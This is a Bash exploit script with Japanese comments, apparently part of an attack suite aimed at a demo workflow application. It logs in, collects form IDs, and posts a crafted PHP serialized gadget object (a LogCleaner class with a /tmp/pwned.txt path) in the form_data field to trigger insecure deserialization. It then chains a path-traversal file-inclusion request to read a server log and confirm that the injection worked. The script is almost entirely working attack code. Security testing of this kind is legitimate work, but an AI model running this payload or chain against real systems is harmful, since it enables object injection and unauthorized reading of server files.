#!/bin/bash
# 安全でないデシリアライゼーション（PHP Object Injection）
# 対象: POST /workflow/applications の form_data
#
# ワークフロー申請フォームは動的フィールドを form_data[フィールド名]=値 という
# 配列形式で送る。これを手元で素直にフォーム通りに送ってもオブジェクト注入は
# 起きない（配列はそのまま serialize() され直されるだけ）。
# 攻撃者は「このフォームは form_data を丸ごと受け取っている。配列のラッパーを
# 外して form_data=<値> を直接送ったらどうなるか」を試す——という、
# パラメータ改ざんの基本的な一手。

source "$(dirname "$0")/common.sh"

CREDS="${ATTACKER_CREDS:-hanako.tanaka@email.demo.nrkk.technology:password}"
EMAIL=$(echo "$CREDS" | cut -d: -f1)
PASS=$(echo "$CREDS" | cut -d: -f2-)

log "=== 安全でないデシリアライゼーション（PHP Object Injection） ==="
log "ログイン: $EMAIL"
login "$EMAIL" "$PASS" > /dev/null
sleep_delay

# Step1: 申請可能なテンプレートと承認者候補のIDを実際の画面から取得する
log "Step1: 申請フォームから有効な template_id / approver_id を取得..."
TEMPLATES_BODY=$(get "/workflow/templates")
TEMPLATE_ID=$(echo "$TEMPLATES_BODY" | grep -oP '/workflow/applications/create/\K\d+' | head -1)
if [ -z "$TEMPLATE_ID" ]; then
    err "申請可能なテンプレートが見つからない。中断。"
    exit 1
fi
ok "テンプレートID: $TEMPLATE_ID"

CREATE_BODY=$(get "/workflow/applications/create/$TEMPLATE_ID")
APPROVER_ID=$(echo "$CREATE_BODY" | grep -oP '<option value="\K[0-9]+' | head -1)
if [ -z "$APPROVER_ID" ]; then
    err "承認者候補が見つからない。中断。"
    exit 1
fi
ok "承認者ID: $APPROVER_ID"
sleep_delay

# Step2: 正規の送り方（フォーム通りの form_data[field]=value）で動作確認
log "Step2: 通常申請（form_data を配列形式で送信）で動作確認..."
CSRF=$(get_csrf "/workflow/applications/create/$TEMPLATE_ID")
NORMAL_STATUS=$(curl -s -o /dev/null -w "%{http_code}" \
    -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
    -X POST "$BASE_URL/workflow/applications" \
    --data-urlencode "_token=${CSRF}" \
    --data-urlencode "template_id=${TEMPLATE_ID}" \
    --data-urlencode "approver_id=${APPROVER_ID}" \
    --data-urlencode "action=draft" \
    --data-urlencode "form_data[memo]=normal_value")
ok "通常申請: HTTP $NORMAL_STATUS"
sleep_delay

# Step3: form_data を配列ではなく生のシリアライズ済み文字列として直接送る
# （UIは form_data[xxx]=... しか送らないが、サーバーが互換のために生文字列も
#  受け入れているかどうかを試す）
GADGET_PAYLOAD='O:22:"App\Support\LogCleaner":2:{s:7:"logPath";s:14:"/tmp/pwned.txt";s:6:"action";s:6:"rotate";}'
log "Step3: form_data に生のシリアライズ済みオブジェクトを直接送信..."
CSRF=$(get_csrf "/workflow/applications/create/$TEMPLATE_ID")
EXPLOIT_RESP=$(curl -s -i \
    -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
    -X POST "$BASE_URL/workflow/applications" \
    --data-urlencode "_token=${CSRF}" \
    --data-urlencode "template_id=${TEMPLATE_ID}" \
    --data-urlencode "approver_id=${APPROVER_ID}" \
    --data-urlencode "action=draft" \
    --data-urlencode "form_data=${GADGET_PAYLOAD}")
APP_ID=$(echo "$EXPLOIT_RESP" | grep -ioP 'location:.*/workflow/applications/\K[0-9]+' | head -1)
if [ -n "$APP_ID" ]; then
    ok "申請作成成功（application id=$APP_ID）。form_data が配列チェックを素通りした"
else
    warn "申請の作成に失敗。form_data が文字列として受理されなかった可能性"
fi
sleep_delay

# Step4: 申請詳細を開くと unserialize() が走る → ガジェットの __destruct() が発火する
if [ -n "$APP_ID" ]; then
    log "Step4: 申請詳細を開いて unserialize() を発火させる..."
    get "/workflow/applications/$APP_ID" > /dev/null
    ok "GET /workflow/applications/$APP_ID 実行済み（サーバー側で unserialize() → LogCleaner::__destruct() が走るはず）"
    sleep_delay

    # Step5: 既知の LFI (06_lfi.sh と同じ脆弱箇所) で副作用ログを読み、注入が本当に
    # 効いたことを確認する。別の脆弱性と組み合わせた実害確認は攻撃者が普通にやる手口。
    # LFIの基準ディレクトリ(storage/app/public/files/)は誰かが一度でもファイルを
    # アップロードしていないと存在しない。確実性を上げるため無害なファイルを1つ上げておく。
    log "Step5a: LFIの基準ディレクトリを確実に用意するため無害なファイルをアップロード..."
    echo "probe" > /tmp/.deserialize_probe.txt
    CSRF=$(get_csrf "/files")
    curl -s -o /dev/null \
        -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
        -X POST "$BASE_URL/files/upload" \
        -F "_token=${CSRF}" \
        -F "file=@/tmp/.deserialize_probe.txt"
    rm -f /tmp/.deserialize_probe.txt
    sleep_delay

    log "Step5b: LFI で storage/logs/cleaner.log を読み、__destruct() の副作用を確認..."
    CLEANER_LOG=$(get "/files/preview?path=..%2F..%2F..%2Flogs%2Fcleaner.log")
    if echo "$CLEANER_LOG" | grep -q "LogCleaner::__destruct called"; then
        ok "!!! PHP Object Injection 成功を確認 !!!"
        echo "$CLEANER_LOG" | grep "LogCleaner::__destruct called" | tail -3
    else
        warn "cleaner.log からの確認は取れなかった（LFI経路が別途ブロックされている可能性）"
    fi
fi

log "デシリアライゼーション攻撃完了"
